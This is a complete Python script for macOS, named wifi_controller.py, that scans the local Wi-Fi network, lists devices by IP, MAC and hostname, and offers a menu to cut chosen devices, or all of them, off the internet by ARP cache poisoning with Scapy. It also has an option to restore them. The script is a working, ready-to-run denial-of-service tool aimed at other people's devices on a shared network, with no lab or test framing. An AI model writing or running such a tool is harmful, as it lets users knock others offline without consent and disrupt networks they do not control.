#!/usr/bin/env python3
"""
wifi_controller.py - Network controller for macOS
Shows all devices on Wi-Fi with their hostnames, cuts selected devices (ARP poison), restores connectivity.
Fully fixed: No Scapy warnings about missing Ethernet destination MAC.
Requires: sudo pip3 install scapy netifaces
"""

import sys
import os
import subprocess
import time
from scapy.all import ARP, Ether, srp, send
import netifaces

# ---------- Helper Functions ----------
def get_default_interface():
    """Get default network interface (usually en0 for Wi-Fi)"""
    gws = netifaces.gateways()
    if netifaces.AF_INET in gws['default']:
        return gws['default'][netifaces.AF_INET][1]
    return "en0"

def get_my_ip_mac(iface):
    """Get own IP and MAC address on given interface"""
    try:
        ip = subprocess.check_output(f"ipconfig getifaddr {iface}", shell=True).decode().strip()
        mac = subprocess.check_output(f"ifconfig {iface} | grep ether | awk '{{print $2}}'", shell=True).decode().strip()
        return ip, mac
    except:
        return None, None

def get_gateway_ip(iface):
    """Get gateway IP address"""
    try:
        gw = subprocess.check_output(f"netstat -rn | grep default | grep {iface} | awk '{{print $2}}'", shell=True).decode().strip()
        return gw
    except:
        return None

def get_gateway_mac(gateway_ip, iface):
    """Get MAC address of gateway via ARP"""
    try:
        result = subprocess.check_output(f"arp -n {gateway_ip} | grep {gateway_ip} | awk '{{print $3}}'", shell=True).decode().strip()
        return result if result else None
    except:
        return None

def get_hostname(ip):
    """
    Try to get friendly device name using:
    1. Reverse DNS (dig -x)
    2. mDNS / Bonjour (.local) via multicast DNS query
    Returns a cleaned name or None.
    """
    # Method 1: Reverse DNS
    try:
        result = subprocess.check_output(f"dig +short -x {ip}", shell=True, timeout=2).decode().strip()
        if result and not result.endswith('.in-addr.arpa.'):
            name = result.rstrip('.')
            if name.endswith('.local'):
                name = name[:-6]
                name = name.replace('-', ' ').title()
            return name
    except:
        pass

    # Method 2: mDNS query (Bonjour)
    try:
        parts = ip.split('.')
        reverse_ptr = f"{parts[3]}.{parts[2]}.{parts[1]}.{parts[0]}.in-addr.arpa"
        cmd = f"dig @224.0.0.251 -p 5353 -t PTR {reverse_ptr} +short +time=1"
        result = subprocess.check_output(cmd, shell=True, timeout=2).decode().strip()
        if result:
            name = result.rstrip('.')
            if name.endswith('.local'):
                name = name[:-6]
                name = name.replace('-', ' ').title()
            return name
    except:
        pass

    # Method 3: NetBIOS (for Windows devices, requires nmblookup)
    try:
        result = subprocess.check_output(f"nmblookup -A {ip} 2>/dev/null | grep '<00>' | head -1 | awk '{{print $1}}'", shell=True, timeout=2).decode().strip()
        if result:
            return result.upper()
    except:
        pass

    return None

def scan_devices(ip_range, iface):
    """ARP scan to find live devices"""
    arp = ARP(pdst=ip_range)
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = ether / arp
    result = srp(packet, timeout=3, iface=iface, verbose=False)[0]
    devices = []
    for sent, received in result:
        devices.append({'ip': received.psrc, 'mac': received.hwsrc})
    # Remove duplicates by IP
    seen = set()
    unique = []
    for d in devices:
        if d['ip'] not in seen:
            seen.add(d['ip'])
            unique.append(d)
    return unique

def cut_device(target_ip, gateway_ip, iface, target_mac=None, count=5):
    """
    Disconnect a target by poisoning its ARP cache.
    No Scapy warnings because we explicitly set Ethernet destination MAC.
    """
    # Get target MAC if not provided
    if not target_mac or target_mac == "ff:ff:ff:ff:ff:ff":
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
                         timeout=2, iface=iface, verbose=False)
            if ans:
                target_mac = ans[0][1].hwsrc
            else:
                target_mac = "ff:ff:ff:ff:ff:ff"
        except:
            target_mac = "ff:ff:ff:ff:ff:ff"

    fake_mac = "00:00:00:00:00:00"
    ether = Ether(dst=target_mac, src=fake_mac)
    arp = ARP(op=2,                      # is-at reply
              hwsrc=fake_mac,            # sender hardware address (fake gateway)
              psrc=gateway_ip,           # sender IP (gateway)
              hwdst=target_mac,          # target hardware address
              pdst=target_ip)            # target IP
    packet = ether / arp
    send(packet, iface=iface, verbose=False, count=count)

def restore_device(target_ip, gateway_ip, gateway_mac, iface, target_mac=None, count=5):
    """
    Restore connectivity by sending correct gateway MAC.
    Also needs explicit Ethernet destination.
    """
    # Get target MAC if not provided
    if not target_mac or target_mac == "ff:ff:ff:ff:ff:ff":
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
                         timeout=2, iface=iface, verbose=False)
            if ans:
                target_mac = ans[0][1].hwsrc
            else:
                target_mac = "ff:ff:ff:ff:ff:ff"
        except:
            target_mac = "ff:ff:ff:ff:ff:ff"

    ether = Ether(dst=target_mac, src=gateway_mac)
    arp = ARP(op=2,
              hwsrc=gateway_mac,
              psrc=gateway_ip,
              hwdst=target_mac,
              pdst=target_ip)
    packet = ether / arp
    send(packet, iface=iface, verbose=False, count=count)

# ---------- Main Interactive Menu ----------
def main():
    # Check for sudo
    if os.geteuid() != 0:
        print("[!] This tool requires root privileges. Run with: sudo python3 wifi_controller.py")
        sys.exit(1)

    # Setup interface
    iface = get_default_interface()
    print(f"[*] Using interface: {iface}")

    # Get network info
    my_ip, my_mac = get_my_ip_mac(iface)
    if not my_ip:
        print("[!] Could not determine your IP. Are you connected to Wi-Fi?")
        sys.exit(1)

    gateway_ip = get_gateway_ip(iface)
    if not gateway_ip:
        print("[!] Could not find gateway IP.")
        sys.exit(1)

    gateway_mac = get_gateway_mac(gateway_ip, iface)
    if not gateway_mac:
        print("[!] Could not find gateway MAC. ARP table may be empty. Trying to ping gateway first...")
        subprocess.call(f"ping -c 1 {gateway_ip}", shell=True, stdout=subprocess.DEVNULL)
        gateway_mac = get_gateway_mac(gateway_ip, iface)

    subnet = ".".join(my_ip.split(".")[:3]) + ".0/24"
    print(f"[*] Your IP: {my_ip}")
    print(f"[*] Gateway: {gateway_ip} (MAC: {gateway_mac})")
    print(f"[*] Scanning {subnet} ...")

    devices = scan_devices(subnet, iface)
    if not devices:
        print("[!] No devices found. Check network.")
        sys.exit(1)

    # Add hostnames to devices
    print("[*] Resolving device names (may take a few seconds)...")
    for dev in devices:
        hostname = get_hostname(dev['ip'])
        dev['hostname'] = hostname if hostname else ""

    # Display devices
    print("\n=== Devices on your Wi-Fi ===")
    print(f"{'#':<3} {'IP Address':<16} {'MAC Address':<18} {'Device Name'}")
    print("-" * 65)
    my_index = None
    for idx, dev in enumerate(devices):
        note = ""
        if dev['ip'] == my_ip:
            note = "<<< YOU"
            my_index = idx
        if dev['ip'] == my_ip and not dev['hostname']:
            try:
                my_name = subprocess.check_output("scutil --get ComputerName", shell=True).decode().strip()
                dev['hostname'] = my_name
            except:
                pass
        name_display = dev['hostname'] if dev['hostname'] else "(unknown)"
        print(f"{idx+1:<3} {dev['ip']:<16} {dev['mac']:<18} {name_display} {note}")

    if my_index is not None:
        print(f"\n[+] Your device is #{my_index+1}")

    # Main action loop
    cut_targets = []   # store IPs we have cut for easy restoration
    while True:
        print("\n--- Menu ---")
        print("1. Cut device(s)")
        print("2. Restore all cut devices")
        print("3. Restore specific device")
        print("4. Show current cut list")
        print("5. Exit")
        choice = input("Choose (1-5): ").strip()

        if choice == "1":
            print("\n[?] Enter numbers to CUT (comma-separated, e.g., 1,3,5)")
            print("    Or type 'all' to cut everyone except yourself.")
            sel = input("> ").strip()
            targets = []
            if sel.lower() == 'all':
                for idx, dev in enumerate(devices):
                    if dev['ip'] != my_ip and dev['ip'] != gateway_ip:
                        targets.append(dev['ip'])
            else:
                try:
                    indices = [int(x.strip()) for x in sel.split(',')]
                    for idx in indices:
                        if 1 <= idx <= len(devices):
                            ip = devices[idx-1]['ip']
                            if ip == my_ip:
                                print(f"[!] Skipping yourself (#{idx})")
                            elif ip == gateway_ip:
                                print(f"[!] Skipping gateway (#{idx})")
                            else:
                                targets.append(ip)
                        else:
                            print(f"[!] Invalid number: {idx}")
                except:
                    print("[!] Invalid input.")
                    continue

            if not targets:
                print("[!] No valid targets selected.")
                continue

            print(f"\n[*] Cutting {len(targets)} device(s)...")
            for ip in targets:
                # Find target MAC from devices list if available
                target_mac = None
                for d in devices:
                    if d['ip'] == ip:
                        target_mac = d['mac']
                        break
                print(f"    Disconnecting {ip} ({target_mac})")
                cut_device(ip, gateway_ip, iface, target_mac=target_mac, count=5)
                if ip not in cut_targets:
                    cut_targets.append(ip)
            print("[+] Done. Devices are now disconnected. They will recover automatically after ~1-2 minutes.")
            print("    Use option 2 or 3 to restore them immediately.")

        elif choice == "2":
            if not cut_targets:
                print("[!] No cut devices in memory. (You may still have cut devices not tracked)")
                print("    Use option 3 to restore by IP directly.")
                continue
            print(f"[*] Restoring {len(cut_targets)} device(s)...")
            for ip in cut_targets:
                print(f"    Restoring {ip}")
                target_mac = None
                for d in devices:
                    if d['ip'] == ip:
                        target_mac = d['mac']
                        break
                restore_device(ip, gateway_ip, gateway_mac, iface, target_mac=target_mac, count=5)
            cut_targets = []
            print("[+] Done. Devices should have internet back now.")

        elif choice == "3":
            ip = input("Enter IP address to restore: ").strip()
            if not ip:
                continue
            print(f"[*] Restoring {ip}")
            target_mac = None
            for d in devices:
                if d['ip'] == ip:
                    target_mac = d['mac']
                    break
            restore_device(ip, gateway_ip, gateway_mac, iface, target_mac=target_mac, count=5)
            if ip in cut_targets:
                cut_targets.remove(ip)
            print("[+] Done.")

        elif choice == "4":
            if cut_targets:
                print("Currently cut devices (tracked):")
                for ip in cut_targets:
                    print(f"  - {ip}")
            else:
                print("No tracked cut devices.")

        elif choice == "5":
            print("[*] Exiting. Cut devices will recover automatically after ARP cache timeout.")
            print("    To restore immediately, re-run script and choose option 2 or 3.")
            break
        else:
            print("[!] Invalid choice.")

if __name__ == "__main__":
    if not sys.platform.startswith('darwin'):
        print("This script is designed for macOS.")
        sys.exit(1)
    main()